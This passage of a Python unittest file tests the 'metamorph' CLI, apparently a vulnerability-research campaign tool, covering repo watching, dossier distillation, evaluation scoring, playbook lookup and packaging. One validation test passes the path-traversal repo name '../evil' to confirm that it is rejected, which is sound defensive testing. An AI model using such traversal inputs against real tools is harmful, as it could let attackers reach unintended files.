        self.assertEqual(report["results"][0]["hits"][0]["sha"], "2222222")
        self.assertEqual(
            self.run_cli(["sentinel-watch", str(config), "--api-url", self.api, "--apply"])[0], 0
        )
        self.assertEqual(
            json.loads(config.read_text(encoding="utf-8"))["repos"][0]["baseline"], "2222222"
        )
        self.assertEqual(
            self.run_cli(["sentinel-watch", str(config), "--api-url", self.api, "--check"])[0], 0
        )

    def test_init_sets_baseline_and_validates_repo_and_sha(self) -> None:
        tmp = self.make_tmp_dir()
        cfg = tmp / "watch.json"
        self.assertEqual(
            self.run_cli(
                ["sentinel-watch", str(cfg), "--repo", "o/r", "--api-url", self.api, "--init"]
            )[0],
            0,
        )
        self.assertEqual(
            json.loads(cfg.read_text(encoding="utf-8"))["repos"][0]["baseline"], "2222222"
        )

        # Invalid repo and invalid API SHA fail via die() to stderr with exit code 2.
        self.assertEqual(
            self.run_cli_exit(
                ["sentinel-watch", str(tmp / "bad1.json"), "--repo", "../evil", "--api-url", self.api, "--init"]
            )[0],
            2,
        )
        self.assertEqual(
            self.run_cli_exit(
                ["sentinel-watch", str(tmp / "bad2.json"), "--repo", "o/badsha", "--api-url", self.api, "--init"]
            )[0],
            2,
        )

    def test_word_boundary_compare_etag_and_cli_bounds(self) -> None:
        self.assertEqual(mm.sentinel_scan("o/wordb", baseline="1111111", api_url=self.api)["hits"], [])

        res_cmp = mm.sentinel_scan("o/cmp", baseline="1111111", api_url=self.api)
        self.assertEqual(res_cmp["newest"], "4444444")
        self.assertEqual(len(res_cmp["hits"]), 1)
        res_304 = mm.sentinel_scan("o/cmp", baseline="1111111", api_url=self.api, etag='"e1"')
        self.assertTrue(res_304.get("not_modified"))

        tmp = self.make_tmp_dir()
        cfg = tmp / "w.json"
        cfg.write_text(
            json.dumps({"schema": "metamorph/sentinel-watch@1", "repos": ["o/r"]}),
            encoding="utf-8",
        )
        self.assertEqual(self.run_cli(["sentinel-watch", str(cfg), "--loop", "0"])[0], 0)
        self.assertEqual(self.run_cli_exit(["sentinel-watch", str(cfg), "--interval", "-1"])[0], 2)
        self.assertEqual(self.run_cli(["sentinel-watch", str(cfg), "--api-url", self.api, "--init"])[0], 0)
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["repos"][0]["baseline"], "2222222")

    def test_watch_skips_disabled_repos(self) -> None:
        tmp = self.make_tmp_dir()
        cfg = tmp / "watch.json"
        cfg.write_text(
            json.dumps(
                {
                    "schema": "metamorph/sentinel-watch@1",
                    "repos": [{"repo": "o/r", "baseline": "1111111", "enabled": False}],
                }
            ),
            encoding="utf-8",
        )
        out = tmp / "report.json"
        self.assertEqual(
            self.run_cli(
                ["sentinel-watch", str(cfg), "--api-url", self.api, "--check", "--out", str(out)]
            )[0],
            0,
        )
        self.assertEqual(json.loads(out.read_text(encoding="utf-8"))["results"], [])
        self.assertEqual(self.run_cli(["sentinel-watch", str(cfg), "--api-url", self.api, "--init"])[0], 0)

    def test_sentinel_multi_commit_compare_baseline_missing_include_docs_and_etag_clear(self) -> None:
        api = self.api

        multi_res = mm.sentinel_scan("o/multi", baseline="1111111", api_url=api)
        self.assertEqual(multi_res["checked"], 2)
        self.assertEqual(multi_res["newest"], "6666666")
        self.assertEqual({h["scope"] for h in multi_res["hits"]}, {"code", "docs"})

        miss_res = mm.sentinel_scan("o/missingbase", baseline="aaaaaaa", api_url=api)
        self.assertTrue(miss_res["baseline_missing"])
        self.assertEqual(miss_res["newest"], "8888888")

        init_res = mm.sentinel_scan("o/missingbase", baseline=None, api_url=api)
        self.assertTrue(init_res["initialized"])
        self.assertEqual(init_res["baseline"], "8888888")

        tmp = self.make_tmp_dir()
        docs_cfg = tmp / "docs-watch.json"
        docs_cfg.write_text(
            json.dumps(
                {
                    "schema": "metamorph/sentinel-watch@1",
                    "repos": [{"repo": "o/docsonly", "baseline": "1111111"}],
                }
            ),
            encoding="utf-8",
        )
        self.assertEqual(
            self.run_cli(["sentinel-watch", str(docs_cfg), "--api-url", api, "--check"])[0], 0
        )
        self.assertEqual(
            self.run_cli(
                ["sentinel-watch", str(docs_cfg), "--api-url", api, "--check", "--include-docs"]
            )[0],
            1,
        )

        etag_cfg = tmp / "etag-watch.json"
        etag_cfg.write_text(
            json.dumps(
                {
                    "schema": "metamorph/sentinel-watch@1",
                    "repos": [{"repo": "o/multi", "baseline": "1111111", "etag": '"stale-1"'}],
                }
            ),
            encoding="utf-8",
        )
        self.assertEqual(
            self.run_cli(["sentinel-watch", str(etag_cfg), "--api-url", api, "--init", "--force"])[0],
            0,
        )
        init_saved = json.loads(etag_cfg.read_text(encoding="utf-8"))
        self.assertEqual(init_saved["repos"][0]["baseline"], "6666666")
        self.assertNotIn("etag", init_saved["repos"][0])

        etag_cfg.write_text(
            json.dumps(
                {
                    "schema": "metamorph/sentinel-watch@1",
                    "repos": [
                        {"repo": "o/multi", "baseline": "1111111", "etag": '"stale-2"'},
                        {"repo": "o/cmp", "baseline": "1111111", "etag": '"e1"'},
                        {"repo": "o/missingbase", "baseline": "aaaaaaa"},
                    ],
                }
            ),
            encoding="utf-8",
        )
        rc_ap, out_ap, _ = self.run_cli(["sentinel-watch", str(etag_cfg), "--api-url", api, "--apply"])
        self.assertEqual(rc_ap, 0)
        self.assertIn("(baseline missing)", out_ap)
        self.assertIn("not modified (304)", out_ap)
        applied = json.loads(etag_cfg.read_text(encoding="utf-8"))
        self.assertEqual(applied["repos"][0]["baseline"], "6666666")
        self.assertNotIn("etag", applied["repos"][0])
        self.assertEqual(applied["repos"][1]["etag"], '"e1"')
        # missingbase had baseline_gap=True so baseline was NOT blindly advanced.
        self.assertEqual(applied["repos"][2]["baseline"], "aaaaaaa")

        err_cfg = tmp / "err-watch.json"
        err_cfg.write_text(
            json.dumps(
                {"schema": "metamorph/sentinel-watch@1", "repos": [{"repo": "o/nope", "baseline": "1111111"}]}
            ),
            encoding="utf-8",
        )
        self.assertEqual(self.run_cli(["sentinel-watch", str(err_cfg), "--api-url", api])[0], 2)
        self.assertEqual(self.run_cli_exit(["sentinel-watch", str(tmp / "absent.json")])[0], 2)
        self.assertEqual(self.run_cli_exit(["sentinel-watch", str(err_cfg), "--limit", "0"])[0], 2)


class DistillEvolveDoctorEvalGuideTests(_HermeticTestCase):
    def test_is_stale_90_day_boundary(self) -> None:
        now = datetime(2026, 12, 24, 12, 0, 0, tzinfo=timezone.utc)
        fresh = {"at": (now - timedelta(days=30)).strftime("%Y-%m-%dT%H:%M:%SZ")}
        edge = {"at": (now - timedelta(days=90)).strftime("%Y-%m-%dT%H:%M:%SZ")}
        stale = {"at": (now - timedelta(days=91)).strftime("%Y-%m-%dT%H:%M:%SZ")}
        self.assertFalse(mm._is_stale(fresh, days=90, now=now))
        self.assertFalse(mm._is_stale(edge, days=90, now=now))
        self.assertTrue(mm._is_stale(stale, days=90, now=now))
        self.assertFalse(mm._is_stale({"at": "not-an-iso"}, days=90, now=now))

    def test_distill_dossier_lru_dedupe_dup_hypotheses_and_readonly_check(self) -> None:
        d = fill_dossier(self.make_tmp_dir() / "acme")
        t1, t2, t3 = _iso_days_ago(5), _iso_days_ago(3), _iso_days_ago(1)
        rows = [
            {"at": t1, "kind": "dead-end", "text": "relogged", "source": "test"},
            {"at": t2, "kind": "dead-end", "text": "older-unique", "source": "test"},
            {"at": t3, "kind": "dead-end", "text": "relogged", "source": "test"},
        ]
        (d / "memory.jsonl").write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")

        # Duplicate hypotheses detected by distill_dossier.
        hyps = json.loads((d / "hypotheses.json").read_text(encoding="utf-8"))
        hyps["hypotheses"].append(dict(hyps["hypotheses"][0], id="H-002"))
        (d / "hypotheses.json").write_text(json.dumps(hyps), encoding="utf-8")

        rc_chk, out_chk, _ = self.run_cli(["distill", str(d), "--check", "--json"])
        self.assertEqual(rc_chk, 1)
        chk_data = json.loads(out_chk)
        self.assertTrue(chk_data["drift"])
        self.assertEqual(chk_data["hypothesis_duplicates"], ["H-002"])
        self.assertFalse((d / "distill-report.json").exists())

        rep_lru = mm.distill_dossier(d, apply=True, max_memory=1)
        self.assertEqual(rep_lru["memory_kept"], 1)
        self.assertEqual(rep_lru["memory_removed"], 2)
        self.assertTrue((d / "memory.archive.jsonl").exists())
        kept = [json.loads(ln) for ln in (d / "memory.jsonl").read_text(encoding="utf-8").splitlines()]
        self.assertEqual(kept, [{"at": t3, "kind": "dead-end", "text": "relogged", "source": "test"}])

        rep_zero = mm.distill_dossier(d, apply=False, max_memory=0)
        self.assertEqual(rep_zero["memory_kept"], 0)
        self.assertEqual(rep_zero["memory_removed"], 1)

    def test_distill_repo_overlong_standalone_word_budget_and_dup_headings(self) -> None:
        report = mm.distill_repo(mm.REPO_ROOT)
        self.assertGreaterEqual(report["references"], 33)
        self.assertEqual(report["overlong"], [])

        # Standalone skill directory layout (`<dir>/references` without `skills/metamorph/`).
        standalone = self.make_tmp_dir() / "standalone-skill"
        refs = standalone / "references"
        refs.mkdir(parents=True)
        (refs / "over401.md").write_text(
            "# Over\n\n## Shared Custom Heading\n" + "line\n" * 400, encoding="utf-8"
        )
        (refs / "overwords.md").write_text(
            "# Other\n\n## Shared Custom Heading\n" + ("word " * 2600) + "\n", encoding="utf-8"
        )
        rep = mm.distill_repo(standalone, max_ref_lines=400, max_ref_words=2500)
        self.assertEqual([x["file"] for x in rep["overlong"]], ["over401.md"])
        self.assertEqual([x["file"] for x in rep["overlong_words"]], ["overwords.md"])
        self.assertTrue(any(dup["heading"] == "shared custom heading" for dup in rep["duplicate_headings"]))

        self.assertEqual(self.run_cli(["distill", str(standalone), "--check"])[0], 1)
        self.assertFalse((standalone / "distill-report.json").exists())

    def test_evolve_dossier_repo_and_standalone_modes(self) -> None:
        d = fill_dossier(self.make_tmp_dir() / "ev")
        rows = [
            {"at": _iso_days_ago(2), "kind": "dead-end", "text": "udp parser", "source": "test"},
            {"at": _iso_days_ago(1), "kind": "dead-end", "text": "udp parser", "source": "test"},
        ]
        (d / "memory.jsonl").write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
        rc, out, _ = self.run_cli(["evolve", str(d), "--apply", "--json"])
        self.assertEqual(rc, 0)
        rep = json.loads(out)
        self.assertEqual(rep["verify_verdict"], "PASS")
        self.assertTrue(rep["pass"])
        self.assertTrue((d / "evolution-report.json").exists())

        hyps = json.loads((d / "hypotheses.json").read_text(encoding="utf-8"))
        hyps["hypotheses"][0]["evidence"] = []
        (d / "hypotheses.json").write_text(json.dumps(hyps), encoding="utf-8")
        rc_v, out_v, _ = self.run_cli(["evolve", str(d), "--json"])
        self.assertEqual(rc_v, 1)
        self.assertEqual(json.loads(out_v)["verify_verdict"], "REJECT")

        fake_eval = {"score": 100, "total": 100, "min_score": 90, "pass": True, "checks": []}
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_eval):
            rc_r, out_r, _ = self.run_cli(["evolve", str(mm.REPO_ROOT), "--json"])
        self.assertEqual(rc_r, 0)
        self.assertEqual(json.loads(out_r)["eval_score"], 100)

        # Standalone skill dir triggers mode="standalone".
        standalone = self.make_tmp_dir() / "skill-only"
        (standalone / "references").mkdir(parents=True)
        (standalone / "references" / "alpha.md").write_text("# Alpha\n\nBody.\n", encoding="utf-8")
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_eval):
            rc_st, out_st, _ = self.run_cli(["evolve", str(standalone), "--json"])
        self.assertEqual(rc_st, 0)
        self.assertEqual(json.loads(out_st)["mode"], "standalone")

    def test_doctor_text_json_and_failure_exit_1(self) -> None:
        cache_dir = self.make_tmp_dir() / "cache"
        with mock.patch("metamorph_lib.config.CACHE", cache_dir):
            rc, out, _ = self.run_cli(["doctor"])
            self.assertEqual(rc, 0)
            self.assertIn(f"metamorph {mm.VERSION}", out)
            self.assertIn("references>=33", out)
            self.assertIn("metamorph init dossiers/demo --name demo", out)

            rc_j, out_j, _ = self.run_cli(["doctor", "--json"])
            self.assertEqual(rc_j, 0)
            doc_j = json.loads(out_j)
            self.assertEqual(doc_j["schema"], "metamorph/doctor-report@1")
            self.assertTrue(doc_j["ok"])

        # Doctor failure returns exit 1 (both text & JSON) and standalone omits docs/bootstrap.md.
        with (
            mock.patch(
                "metamorph_lib.maintenance.doctor_checks",
                return_value=[{"check": "templates", "ok": False, "detail": "missing"}],
            ),
            mock.patch("metamorph_lib.config.REPO_ROOT", self.make_tmp_dir()),
        ):
            rc_f, out_f, _ = self.run_cli(["doctor"])
            self.assertEqual(rc_f, 1)
            self.assertIn("FAIL", out_f)
            self.assertNotIn("docs/bootstrap.md", out_f)
            rc_fj, out_fj, _ = self.run_cli(["doctor", "--json"])
            self.assertEqual(rc_fj, 1)
            self.assertFalse(json.loads(out_fj)["ok"])

    def test_guide_index_and_fallback_scan(self) -> None:
        # Real index.json loading & filtering by stage, domain, query, json, and text.
        rc_j, out_j, _ = self.run_cli(["guide", "--stage", "M", "--domain", "web", "--json"])
        self.assertEqual(rc_j, 0)
        rep = json.loads(out_j)
        self.assertEqual(rep["schema"], "metamorph/guide-report@1")
        self.assertEqual(rep["source"], "index.json")
        self.assertGreater(rep["count"], 0)

        rc_q, out_q, _ = self.run_cli(["guide", "--query", "anubis"])
        self.assertEqual(rc_q, 0)
        self.assertIn("playbook(s) matched", out_q)

        rc_none, out_none, _ = self.run_cli(["guide", "--query", "zzzz-no-such-topic-999"])
        self.assertEqual(rc_none, 0)
        self.assertIn("no matching playbooks", out_none)

        # Fallback scan when index.json is absent.
        tmp = self.make_tmp_dir()
        refs = tmp / "references"
        refs.mkdir()
        (refs / "kernel-exploit.md").write_text("# Kernel Guide\n\nSLUB notes.\n", encoding="utf-8")
        (refs / "kev-hunting.md").write_text("# KEV Hunting\n\nCISA notes.\n", encoding="utf-8")
        entries, source = mm.load_reference_index(root=tmp)
        self.assertEqual(source, "fallback-scan")
        self.assertEqual(len(entries), 2)
        self.assertEqual(mm.load_reference_index(root=self.make_tmp_dir())[1], "missing")

    def test_eval_cli_standalone_and_partial_failure_scoring(self) -> None:
        out_file = self.make_tmp_dir() / "eval.json"
        fake_ok = {
            "score": 100,
            "total": 100,
            "min_score": 90,
            "pass": True,
            "checks": [{"check": "doctor", "ok": True, "weight": 100, "detail": "ok"}],
        }
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_ok):
            rc, out, _ = self.run_cli(["eval", "--min-score", "90", "--json", "--out", str(out_file)])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(out)["score"], 100)
        self.assertTrue(out_file.exists())

        # Partial failure returns exit 1 (closes mutation blind spot).
        fake_partial = {
            "score": 60,
            "total": 100,
            "min_score": 90,
            "pass": False,
            "checks": [
                {"check": "doctor", "ok": True, "weight": 60, "detail": "ok"},
                {"check": "unit tests", "ok": False, "weight": 40, "detail": "failed"},
            ],
        }
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_partial):
            rc_pf, out_pf, _ = self.run_cli(["eval", "--min-score", "90"])
        self.assertEqual(rc_pf, 1)
        self.assertIn("FAIL", out_pf)

        # Standalone eval CLI forwarding verified via mocked run_eval (real standalone runs in parallel below).
        fake_sa = {
            "mode": "standalone",
            "score": 100,
            "total": 100,
            "min_score": 100,
            "pass": True,
            "checks": [{"check": "doctor", "ok": True, "weight": 25, "detail": "6/6 checks"}],
        }
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_sa) as m_sa:
            rc_sa, out_sa, _ = self.run_cli(["eval", "--standalone", "--min-score", "100", "--json"])
        self.assertEqual(rc_sa, 0)
        self.assertEqual(m_sa.call_args.kwargs.get("standalone"), True)
        self.assertEqual(json.loads(out_sa)["mode"], "standalone")

        with (
            mock.patch(
                "metamorph_lib.maintenance.doctor_checks",
                return_value=[{"check": "ok", "ok": True, "detail": "ok"}],
            ),
            mock.patch(
                "metamorph_lib.maintenance._run_subprocess_check",
                side_effect=lambda repo, name, cmd, weight: {
                    "check": name,
                    "ok": True,
                    "weight": weight,
                    "detail": "ok",
                },
            ),
            mock.patch(
                "metamorph_lib.maintenance._run_toy_regression",
                return_value={"check": "toy regression", "ok": True, "weight": 10, "detail": "ok"},
            ),
            mock.patch(
                "metamorph_lib.maintenance._run_campaign_smoke",
                return_value={"check": "campaign smoke", "ok": True, "weight": 15, "detail": "ok"},
            ),
        ):
            ev_res = mm.run_eval(mm.REPO_ROOT, min_score=95)
        self.assertEqual(ev_res["score"], ev_res["total"])
        self.assertTrue(ev_res["pass"])

        # Non-JSON text output for eval, distill, and evolve.
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_ok):
            rc_txt, out_txt, _ = self.run_cli(["eval", "--min-score", "90"])
        self.assertEqual(rc_txt, 0)
        self.assertIn("score 100/100", out_txt)

        d_clean = fill_dossier(self.make_tmp_dir() / "distill_txt")
        (d_clean / "memory.jsonl").write_text(
            json.dumps({"at": _iso_days_ago(120), "kind": "note", "text": "old"}) + "\n",
            encoding="utf-8",
        )
        out_distill = self.make_tmp_dir() / "distill.json"
        rc_d, out_d, _ = self.run_cli(["distill", str(d_clean), "--out", str(out_distill)])
        self.assertEqual(rc_d, 0)
        self.assertIn("mode: dossier", out_d)
        self.assertTrue(out_distill.is_file())
        self.assertEqual(self.run_cli_exit(["distill", str(self.make_tmp_dir())])[0], 2)

        rc_dr, out_dr, _ = self.run_cli(["distill", str(mm.REPO_ROOT)])
        self.assertEqual(rc_dr, 0)
        self.assertIn("mode: repo", out_dr)

        out_ev = self.make_tmp_dir() / "evolve.json"
        with mock.patch("metamorph_lib.maintenance.run_eval", return_value=fake_ok):
            rc_er, out_er, _ = self.run_cli(["evolve", str(mm.REPO_ROOT), "--out", str(out_ev)])
        self.assertEqual(rc_er, 0)
        self.assertIn("evolution: PASS", out_er)
        self.assertTrue(out_ev.is_file())
        self.assertEqual(self.run_cli_exit(["evolve", str(self.make_tmp_dir())])[0], 2)

    def test_maintenance_toy_regression_isolation_campaign_smoke_and_subprocess_check(self) -> None:
        from metamorph_lib import maintenance as maint_mod

        absent_res = maint_mod._run_toy_regression(self.make_tmp_dir())
        self.assertFalse(absent_res["ok"])
        self.assertIn("standalone install", absent_res["detail"])
        # Patch shutil.which directly (maintenance imports shutil lazily).
        with mock.patch("shutil.which", return_value=None):
            no_make = maint_mod._run_toy_regression(REPO)
        self.assertFalse(no_make["ok"])
        self.assertIn("make unavailable", no_make["detail"])

        run_real_toy = os.name != "nt" and mm.REPO_ROOT.joinpath("examples", "toy-lab").is_dir()
        toy_dir = REPO / "examples" / "toy-lab"
        before = (
            sorted(p.relative_to(toy_dir).as_posix() for p in toy_dir.rglob("*"))
            if run_real_toy
            else []
        )
        ok_cmd = (
            ["sh", "-c", "echo hello-check"]
            if os.name != "nt"
            else [sys.executable, "-B", "-c", "print('hello-check')"]
        )
        fail_cmd = (
            ["sh", "-c", "exit 2"]
            if os.name != "nt"
            else [sys.executable, "-B", "-c", "import sys; sys.exit(2)"]
        )
        ok_res = maint_mod._run_subprocess_check(REPO, "py-ok", ok_cmd, 5)
        fail_res = maint_mod._run_subprocess_check(REPO, "py-fail", fail_cmd, 5)
        err_res = maint_mod._run_subprocess_check(
            REPO, "missing-bin", ["/nonexistent/metamorph-no-such-binary"], 5
        )
        self.assertTrue(ok_res["ok"])
        self.assertEqual(ok_res["detail"], "hello-check")
        self.assertFalse(fail_res["ok"])
        self.assertFalse(err_res["ok"])

        sa_cache = self.make_tmp_dir() / "eval_sa_cache"
        with (
            mock.patch("metamorph_lib.config.CACHE", sa_cache),
            ThreadPoolExecutor(max_workers=1) as pool,
        ):
            # Run standalone eval concurrently inside _run_toy_regression's wall-time shadow.
            f_standalone = pool.submit(mm.run_eval, min_score=100, standalone=True)
            toy_res = maint_mod._run_toy_regression(REPO) if run_real_toy else None
            sa_rep = f_standalone.result()

        self.assertEqual(sa_rep["mode"], "standalone")
        self.assertEqual(sa_rep["score"], 100)
        self.assertTrue(sa_rep["pass"])
        smoke = next(c for c in sa_rep["checks"] if c["check"] == "campaign smoke")
        self.assertTrue(smoke["ok"], f"campaign smoke failed: {smoke}")
        self.assertIn("behaved as expected", smoke["detail"])

        if run_real_toy and toy_res is not None:
            after = sorted(p.relative_to(toy_dir).as_posix() for p in toy_dir.rglob("*"))
            self.assertEqual(before, after, "toy regression dirtied examples/toy-lab/")
            self.assertTrue(toy_res["ok"], f"toy regression failed: {toy_res}")
            self.assertTrue(
                toy_res["detail"].startswith("PASS:"),
                f"expected PASS: summary line, got: {toy_res['detail']}",
            )
            for bin_name in ("morphd", "morphd-asan", "morphd-fixed-asan", "morphd-nopt"):
                self.assertFalse((toy_dir / bin_name).exists())


class CliFacadeCompletionAndPackagingTests(_HermeticTestCase):
    def test_cli_build_parser_completion_verbosity_and_init_without_name(self) -> None:
        from metamorph_lib import cli as cli_mod
        from metamorph_lib import config as cfg_mod

        parser = cli_mod.build_parser()
        ns_init = parser.parse_args(["init", "my-campaign"])
        self.assertEqual(ns_init.command, "init")
        self.assertIsNone(ns_init.name)
        ns_orch = parser.parse_args(["orchestrate", "status", "my-campaign", "--json"])
        self.assertEqual(ns_orch.command, "orchestrate")
        self.assertEqual(ns_orch.action, "status")
        self.assertTrue(ns_orch.json)

        d = self.make_tmp_dir() / "auto-named-dossier"
        rc, _, _ = self.run_cli(["init", str(d)])
        self.assertEqual(rc, 0)
        manifest = json.loads((d / "dossier.json").read_text(encoding="utf-8"))
        self.assertEqual(manifest["name"], "auto-named-dossier")

        # Shell completions for bash, zsh, fish + unsupported shell ValueError.
        for shell_name, marker in (
            ("bash", "_metamorph_completions"),
            ("zsh", "#compdef metamorph"),
            ("fish", "complete -c metamorph"),
        ):
            with self.subTest(shell=shell_name):
                rc_c, out_c, _ = self.run_cli(["completion", shell_name])
                self.assertEqual(rc_c, 0)
                self.assertIn(marker, out_c)
        with self.assertRaises(ValueError):
            mm.generate_completion("powershell")

        # Leading & trailing -q / -v global verbosity flags.
        orig_verb = cfg_mod.VERBOSITY
        self.addCleanup(setattr, cfg_mod, "VERBOSITY", orig_verb)
        self.assertEqual(self.run_cli(["-q", "--version"])[0], 0)
        self.assertEqual(self.run_cli(["-v", "completion", "bash"])[0], 0)
        self.assertEqual(cfg_mod.VERBOSITY, 1)
        vbuf = io.StringIO()
        with contextlib.redirect_stderr(vbuf):
            cfg_mod.log_verbose("diag-line")
            cfg_mod.log_warn("warn-line")
        self.assertIn("[verbose] diag-line", vbuf.getvalue())
        self.assertIn("warning: warn-line", vbuf.getvalue())

        self.assertEqual(self.run_cli(["-q", "completion", "bash"])[0], 0)
        self.assertEqual(cfg_mod.VERBOSITY, -1)
        qbuf = io.StringIO()
        with contextlib.redirect_stderr(qbuf):
            cfg_mod.log_verbose("hidden")
            cfg_mod.log_warn("silenced")
        self.assertEqual(qbuf.getvalue(), "")

        self.assertIn("metamorph", parser.format_help())
        code_oh, out_oh, _ = self.run_cli_exit(["orchestrate", "--help"])
        self.assertEqual(code_oh, 0)
        self.assertIn("handoff", out_oh)

    def test_metamorph_facade_dir_unknown_attr_and_nested_patch_restore(self) -> None:
        from metamorph_lib import config as cfg_mod

        names = dir(mm)
        self.assertIn("VERSION", names)
        self.assertIn("check_dossier", names)
        self.assertIn("trap_scan", names)

        with self.assertRaises(AttributeError):
            _ = mm.definitely_unknown_symbol_xyz

        orig_now = cfg_mod.now_iso
        with mock.patch.object(mm, "now_iso", return_value="2026-01-01T00:00:00Z"):
            self.assertEqual(cfg_mod.now_iso(), "2026-01-01T00:00:00Z")
            with mock.patch.object(mm, "now_iso", return_value="2026-02-02T00:00:00Z"):
                self.assertEqual(cfg_mod.now_iso(), "2026-02-02T00:00:00Z")
            self.assertEqual(cfg_mod.now_iso(), "2026-01-01T00:00:00Z")
        self.assertIs(cfg_mod.now_iso, orig_now)

    def test_module_entrypoints_version_and_wheel_resolve_root_fallbacks(self) -> None:
        from metamorph_lib import config as cfg_mod

        env = dict(os.environ)
        env["PYTHONDONTWRITEBYTECODE"] = "1"
        env["PYTHONPATH"] = str(CLI.parent)

        def _run_mod(mod_name: str) -> tuple[str, subprocess.CompletedProcess[str]]:
            return (
                mod_name,
                subprocess.run(
                    [sys.executable, "-B", "-m", mod_name, "--version"],
                    env=env,
                    capture_output=True,
                    text=True,
                    timeout=15,
                    check=False,
                ),
            )

        with ThreadPoolExecutor(max_workers=2) as pool:
            for mod_name, proc in pool.map(_run_mod, ("metamorph_lib", "metamorph_lib.cli")):
                with self.subTest(module=mod_name):
                    self.assertEqual(proc.returncode, 0, proc.stderr)
                    self.assertEqual(proc.stdout.strip(), f"metamorph {mm.VERSION}")

        # cli_command() preserves existing PYTHONPATH and invokes -m metamorph_lib.
        with mock.patch.dict(os.environ, {"PYTHONPATH": "/custom/lib"}):
            argv, cenv = cfg_mod.cli_command("--version")
        self.assertIn("-m", argv)
        self.assertIn("metamorph_lib", argv)
        self.assertIn("/custom/lib", cenv["PYTHONPATH"])

        # _resolve_root() search order:
        # 1) bundled wheel metamorph_lib/_skill_data
        # 2) sysconfig.get_path("data")/share/metamorph
        # 3) sys.prefix/share/metamorph
        # 4) site.getuserbase()/share/metamorph
        # 5) checkout_root fallback
        tmp = self.make_tmp_dir()
        fake_pkg_dir = tmp / "site-packages" / "metamorph_lib"
        fake_cfg_file = fake_pkg_dir / "config.py"
        fake_script = tmp / "site-packages" / "metamorph.py"
        bundled_tmpls = fake_pkg_dir / "_skill_data" / "assets" / "templates"
        bundled_tmpls.mkdir(parents=True)

        with (
            mock.patch.object(cfg_mod, "SCRIPT_PATH", fake_script),
            mock.patch.object(cfg_mod, "__file__", str(fake_cfg_file)),
        ):
            self.assertEqual(cfg_mod._resolve_root().resolve(), (fake_pkg_dir / "_skill_data").resolve())

        # Remove bundled _skill_data -> falls back to sysconfig data, prefix, userbase, checkout.
        bundled_tmpls.rmdir()
        fake_data = tmp / "sysdata"
        data_tmpls = fake_data / "share" / "metamorph" / "assets" / "templates"
        data_tmpls.mkdir(parents=True)
        fake_prefix = tmp / "venv"
        pref_tmpls = fake_prefix / "share" / "metamorph" / "assets" / "templates"
        pref_tmpls.mkdir(parents=True)
        fake_user = tmp / "userbase"
        user_tmpls = fake_user / "share" / "metamorph" / "assets" / "templates"
        user_tmpls.mkdir(parents=True)

        with (
            mock.patch.object(cfg_mod, "SCRIPT_PATH", fake_script),
            mock.patch.object(cfg_mod, "__file__", str(fake_cfg_file)),
            mock.patch("sysconfig.get_path", return_value=str(fake_data)),
            mock.patch.object(sys, "prefix", str(fake_prefix)),
            mock.patch.object(sys, "base_prefix", str(tmp / "other")),
            mock.patch("site.getuserbase", return_value=str(fake_user)),
        ):
            self.assertEqual(cfg_mod._resolve_root(), fake_data / "share" / "metamorph")
            data_tmpls.rmdir()
            self.assertEqual(cfg_mod._resolve_root(), fake_prefix / "share" / "metamorph")
            pref_tmpls.rmdir()
            self.assertEqual(cfg_mod._resolve_root(), fake_user / "share" / "metamorph")
            user_tmpls.rmdir()
            self.assertEqual(cfg_mod._resolve_root(), fake_script.parent.parent)


if __name__ == "__main__":
    unittest.main()
